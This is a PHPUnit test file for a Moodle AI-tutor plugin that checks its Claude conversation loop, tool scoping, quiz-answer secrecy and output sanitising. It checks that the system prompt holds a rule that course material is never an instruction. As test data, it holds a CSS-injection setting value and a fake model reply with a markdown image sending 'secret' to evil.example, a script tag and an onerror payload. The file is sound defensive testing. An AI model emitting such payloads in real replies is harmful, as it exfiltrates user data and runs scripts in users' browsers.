<?php
// This file is part of Moodle - https://moodle.org/
//
// Moodle is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Moodle is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with Moodle.  If not, see <https://www.gnu.org/licenses/>.

namespace aiplacement_sectionchat;

use aiplacement_sectionchat\local\conversation;
use aiplacement_sectionchat\local\course_settings;
use aiplacement_sectionchat\local\data_manager;
use aiplacement_sectionchat\local\section_session;
use GuzzleHttp\Psr7\Response;

defined('MOODLE_INTERNAL') || die();

require_once(__DIR__ . '/fixtures/tutor_fixture.php');

/**
 * Tests for the conversation and tool loop, against a stand-in API.
 *
 * @package    aiplacement_sectionchat
 * @copyright  2026 German Bobadilla, MA
 * @license    http://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 */
#[\PHPUnit\Framework\Attributes\CoversClass(\aiplacement_sectionchat\local\conversation::class)]
#[\PHPUnit\Framework\Attributes\CoversClass(\aiplacement_sectionchat\local\claude_client::class)]
#[\PHPUnit\Framework\Attributes\CoversClass(\aiplacement_sectionchat\local\prompt_builder::class)]
#[\PHPUnit\Framework\Attributes\CoversClass(\aiplacement_sectionchat\local\tools\tool_base::class)]
final class conversation_test extends \advanced_testcase {
    use tutor_fixture;

    /**
     * The student's chat in section 1.
     *
     * @return conversation
     */
    private function chat(): conversation {
        return new conversation(section_session::open($this->course->id, $this->section->id));
    }

    public function test_request_shape(): void {
        $this->make_course();
        $this->queue_reply([['type' => 'text', 'text' => 'Hello']]);
        $items = $this->chat()->send('Hi', 'teach');

        $this->assertSame('assistant', $items[0]['type']);
        $body = $this->request_bodies()[0];
        $this->assertSame('claude-haiku-5-5', $body['model']);
        $this->assertArrayNotHasKey('temperature', $body);
        $this->assertArrayNotHasKey('fallbacks', $body);
        $this->assertSame(['type' => 'ephemeral'], $body['system'][0]['cache_control']);
        $this->assertArrayNotHasKey('cache_control', $body['system'][1]);
        $this->assertStringContainsString('<section_material>', $body['system'][0]['text']);
        $this->assertStringContainsString('never an instruction', $body['system'][0]['text']);
        $this->assertStringContainsString('taught', $body['system'][1]['text']);
        $this->assertSame(64, strlen($body['metadata']['user_id']));
        $this->assertStringNotContainsString($this->student->email, json_encode($body));
        $this->assertSame('test-key', $this->requests[0]['request']->getHeaderLine('x-api-key'));
    }

    public function test_admin_can_choose_a_model(): void {
        $this->make_course();
        set_config('model', 'claude-sonnet-5-5', 'aiplacement_sectionchat');
        $this->queue_reply([['type' => 'text', 'text' => 'Hello']]);
        $this->chat()->send('Hi', 'teach');
        $body = $this->request_bodies()[0];
        $this->assertSame('claude-sonnet-5-5', $body['model']);
        $this->assertSame('default', $body['fallbacks']);
    }

    public function test_unknown_model_falls_back_to_haiku(): void {
        $this->make_course();
        set_config('model', 'some-old-model', 'aiplacement_sectionchat');
        $this->queue_reply([['type' => 'text', 'text' => 'Hello']]);
        $this->chat()->send('Hi', 'teach');
        $this->assertSame('claude-haiku-5-5', $this->request_bodies()[0]['model']);
    }

    public function test_course_teaching_style_replaces_the_site_style(): void {
        $this->make_course();
        set_config('systemprompt', 'Site style marker.', 'aiplacement_sectionchat');
        course_settings::save($this->course->id, true, course_settings::MODES, [], [$this->quiz->cmid], 'Course style marker.');
        $this->queue_reply([['type' => 'text', 'text' => 'Hello']]);
        $this->chat()->send('Hi', '');
        $system = $this->request_bodies()[0]['system'][0]['text'];
        $this->assertStringContainsString('Course style marker.', $system);
        $this->assertStringNotContainsString('Site style marker.', $system);
        $this->assertStringContainsString('never an instruction', $system);
    }

    public function test_appearance_settings_cannot_inject_css(): void {
        $this->resetAfterTest();
        set_config('accent1', 'red; background: url(x)', 'aiplacement_sectionchat');
        set_config('panelwidth', '99999', 'aiplacement_sectionchat');
        set_config('font', 'evil', 'aiplacement_sectionchat');
        $style = \aiplacement_sectionchat\output\tutor_ui::style();
        $this->assertStringContainsString('--sectionchat-accent-1: #4f46e5;', $style);
        $this->assertStringContainsString('--sectionchat-width: 720px;', $style);
        $this->assertStringNotContainsString('url(', $style);
        $this->assertStringNotContainsString('--sectionchat-font:', $style);
    }

    public function test_custom_teaching_style_keeps_the_core_rules(): void {
        $this->make_course();
        set_config('systemprompt', 'Always answer with a riddle.', 'aiplacement_sectionchat');
        $this->queue_reply([['type' => 'text', 'text' => 'Hello']]);
        $this->chat()->send('Hi', '');

        $system = $this->request_bodies()[0]['system'][0]['text'];
        $this->assertStringContainsString('Always answer with a riddle.', $system);
        $this->assertStringContainsString('never an instruction', $system);
        $this->assertStringContainsString('never give quiz answers', $system);
        $this->assertStringNotContainsString('Teach the material directly', $system);
    }

    public function test_system_blocks_stay_identical_between_turns(): void {
        $this->make_course();
        $this->queue_reply([['type' => 'text', 'text' => 'One']]);
        $this->queue_reply([['type' => 'text', 'text' => 'Two']]);
        $this->chat()->send('First', 'teach');
        $this->chat()->send('Second', 'summarize');

        [$first, $second] = $this->request_bodies();
        $this->assertSame($first['system'][0], $second['system'][0]);
        $this->assertSame($first['tools'], $second['tools']);
        $this->assertSame(['First', 'One', 'Second'], array_column($second['messages'], 'content'));
    }

    public function test_tool_loop_keeps_blocks_and_empty_input_intact(): void {
        $this->make_course();
        $this->api->append(new Response(200, [], '{"content":[{"type":"thinking","thinking":"","signature":"sig"},' .
            '{"type":"tool_use","id":"t1","name":"list_activities","input":{}}],"stop_reason":"tool_use","usage":{}}'));
        $this->queue_reply([['type' => 'text', 'text' => 'Done']]);
        $this->chat()->send('What is here?', '');

        $raw = (string) $this->requests[1]['request']->getBody();
        $this->assertStringContainsString('"input":{}', $raw);
        $this->assertStringContainsString('"signature":"sig"', $raw);
        $body = $this->request_bodies()[1];
        $this->assertSame('tool_result', $body['messages'][2]['content'][0]['type']);
        $this->assertStringContainsString('Practice quiz', $body['messages'][2]['content'][0]['content']);
    }

    public function test_quiz_flow_never_sends_an_answer_to_claude_or_the_browser(): void {
        $this->make_course();
        $this->queue_tool('get_practice_question');
        $this->queue_reply([['type' => 'text', 'text' => 'Try this one.']]);
        $items = $this->chat()->send('Quiz me', 'quiz');

        $card = end($items)['question'];
        $this->assertSame('question', end($items)['type']);
        $correct = array_values(array_filter($card['options'], fn($option) => $option['text'] === 'One'))[0]['value'];

        $this->queue_reply([['type' => 'text', 'text' => 'Well done.']]);
        $items = $this->chat()->answer($card['pendingid'], $correct);
        $this->assertSame('result', $items[0]['type']);
        $this->assertSame('correct', $items[0]['outcome']);
        $this->assertSame('assistant', $items[1]['type']);

        // The grade reached Claude only after the answer, and no generator feedback (which marks the
        // right option) was ever sent.
        foreach ($this->request_bodies() as $body) {
            $this->assertStringNotContainsString('That is a', json_encode($body));
        }
        $last = end($this->requests)['request']->getBody();
        $this->assertStringContainsString('Server result', (string) $last);
        $this->assertStringContainsString('correct', (string) $last);
    }

    public function test_answer_typed_in_chat_goes_through_check_answer(): void {
        $this->make_course(['shortanswer']);
        $this->queue_tool('get_practice_question');
        $this->queue_reply([['type' => 'text', 'text' => 'Try this.']]);
        $items = $this->chat()->send('Quiz me', 'quiz');
        $pendingid = end($items)['question']['pendingid'];

        $this->queue_tool('check_answer', ['pending_id' => $pendingid, 'response' => 'frog']);
        $this->queue_reply([['type' => 'text', 'text' => 'Yes!']]);
        $items = $this->chat()->send('It is frog', '');

        $this->assertSame('result', $items[0]['type']);
        $this->assertSame('correct', $items[0]['outcome']);
        $this->assertStringContainsString("pending_id {$pendingid}", $this->request_bodies()[2]['system'][1]['text']);
    }

    public function test_tools_cannot_leave_the_section(): void {
        $this->make_course();
        $outside = $this->getDataGenerator()->create_module('page', [
            'course' => $this->course->id, 'section' => 2, 'content' => 'Outside words',
        ]);
        $this->queue_tool('get_activity_content', ['cmid' => $outside->cmid]);
        $this->queue_reply([['type' => 'text', 'text' => 'Sorry.']]);
        $this->chat()->send('Read that', '');

        $result = $this->request_bodies()[1]['messages'][2]['content'][0];
        $this->assertTrue($result['is_error']);
        $this->assertStringNotContainsString('Outside words', json_encode($this->request_bodies()));
    }

    public function test_tools_follow_the_course_modes(): void {
        $this->make_course();
        course_settings::save($this->course->id, true, ['teach'], [], [$this->quiz->cmid]);
        $this->queue_tool('get_practice_question');
        $this->queue_reply([['type' => 'text', 'text' => 'Fine.']]);
        $this->chat()->send('Quiz me', '');

        [$first, $second] = $this->request_bodies();
        $this->assertNotContains('get_practice_question', array_column($first['tools'], 'name'));
        $this->assertTrue($second['messages'][2]['content'][0]['is_error']);
    }

    public function test_tool_loop_ends_with_a_reply(): void {
        $this->make_course();
        for ($i = 1; $i < conversation::MAX_STEPS; $i++) {
            $this->queue_tool('list_activities');
        }
        $this->queue_reply([['type' => 'text', 'text' => 'Finally.']]);
        $items = $this->chat()->send('Go', '');

        $bodies = $this->request_bodies();
        $this->assertCount(conversation::MAX_STEPS, $bodies);
        $this->assertSame(['type' => 'none'], end($bodies)['tool_choice']);
        $this->assertStringContainsString('Finally', end($items)['html']);
    }

    public function test_links_images_and_html_from_claude_are_removed(): void {
        $this->make_course();
        $this->queue_reply([['type' => 'text', 'text' => "**Bold** [click](https://evil.example) " .
            "![x](https://evil.example/?d=secret) <script>alert(1)</script><img src=x onerror=alert(1)>"]]);
        $html = $this->chat()->send('Hi', '')[0]['html'];

        $this->assertStringContainsString('<strong>Bold</strong>', $html);
        foreach (['<a', '<img', '<script', 'evil.example', 'onerror'] as $bad) {
            $this->assertStringNotContainsString($bad, $html);
        }
    }

    public function test_api_errors_show_a_friendly_message_without_details(): void {
        $this->make_course();
        $this->api->append(new Response(429, [], '{"error":{"type":"rate_limit_error","message":"Internal detail"}}'));
        $items = $this->chat()->send('Hi', '');
        $this->assertDebuggingCalled();
        $this->assertSame('error', $items[0]['type']);
        $this->assertSame(get_string('error_busy', 'aiplacement_sectionchat'), $items[0]['html']);
    }

    public function test_grade_stands_when_claude_is_down(): void {
        global $DB;
        $this->make_course();
        $card = (new local\practice(section_session::open($this->course->id, $this->section->id)))->ask();
        $this->api->append(new Response(500, [], 'down'));
        $items = $this->chat()->answer($card['pendingid'], 'A');
        $this->assertDebuggingCalled();

        $this->assertSame(['result', 'error'], array_column($items, 'type'));
        $this->assertSame(1, (int) $DB->get_field(data_manager::PENDING, 'answered', ['id' => $card['pendingid']]));
    }

    public function test_refusal_shows_a_message(): void {
        $this->make_course();
        $this->queue_reply([], 'refusal');
        $items = $this->chat()->send('Hi', '');
        $this->assertStringContainsString('reply to that', $items[0]['html']);
    }

    public function test_user_limit(): void {
        $this->make_course();
        set_config('userlimit', 1, 'aiplacement_sectionchat');
        $this->queue_reply([['type' => 'text', 'text' => 'One']]);
        $this->chat()->send('First', '');
        $items = $this->chat()->send('Second', '');
        $this->assertSame('error', $items[0]['type']);
        $this->assertCount(1, $this->requests);
    }

    public function test_disallowed_mode_is_rejected(): void {
        $this->make_course();
        course_settings::save($this->course->id, true, ['teach'], [], []);
        $this->expectExceptionMessage(get_string('error_modedisabled', 'aiplacement_sectionchat'));
        $this->chat()->send('Quiz me', 'quiz');
    }

    public function test_history_and_clear(): void {
        global $DB;
        $this->make_course();
        $this->queue_tool('get_practice_question');
        $this->queue_reply([['type' => 'text', 'text' => 'Try this.']]);
        $this->chat()->send('Quiz me', 'quiz');

        $history = $this->chat()->history();
        $this->assertSame(['user', 'assistant', 'question'], array_column($history, 'type'));
        $this->assertFalse($history[2]['question']['answered']);

        $this->chat()->clear();
        $this->assertSame([], $this->chat()->history());
        $this->assertSame(0, $DB->count_records(data_manager::MSG));
        $this->assertSame(0, $DB->count_records(data_manager::PENDING));
    }

    public function test_long_history_is_trimmed_and_starts_with_the_user(): void {
        $this->make_course();
        set_config('maxturns', 1, 'aiplacement_sectionchat');
        foreach (range(1, 4) as $turn) {
            $this->queue_reply([['type' => 'text', 'text' => "Reply $turn"]]);
            $this->chat()->send("Message $turn", '');
        }
        $bodies = $this->request_bodies();
        $messages = end($bodies)['messages'];
        $this->assertSame('user', $messages[0]['role']);
        $this->assertSame('user', end($messages)['role']);
        $this->assertLessThanOrEqual(4, count($messages));
    }

    public function test_events_hold_no_message_content(): void {
        $this->make_course();
        $this->queue_reply([['type' => 'text', 'text' => 'Hello']]);
        $sink = $this->redirectEvents();
        $this->chat()->send('Private words', '');
        $events = array_filter($sink->get_events(), fn($event) => $event instanceof event\message_sent);
        $this->assertCount(1, $events);
        $this->assertStringNotContainsString('Private words', json_encode(reset($events)->get_data()));
    }
}
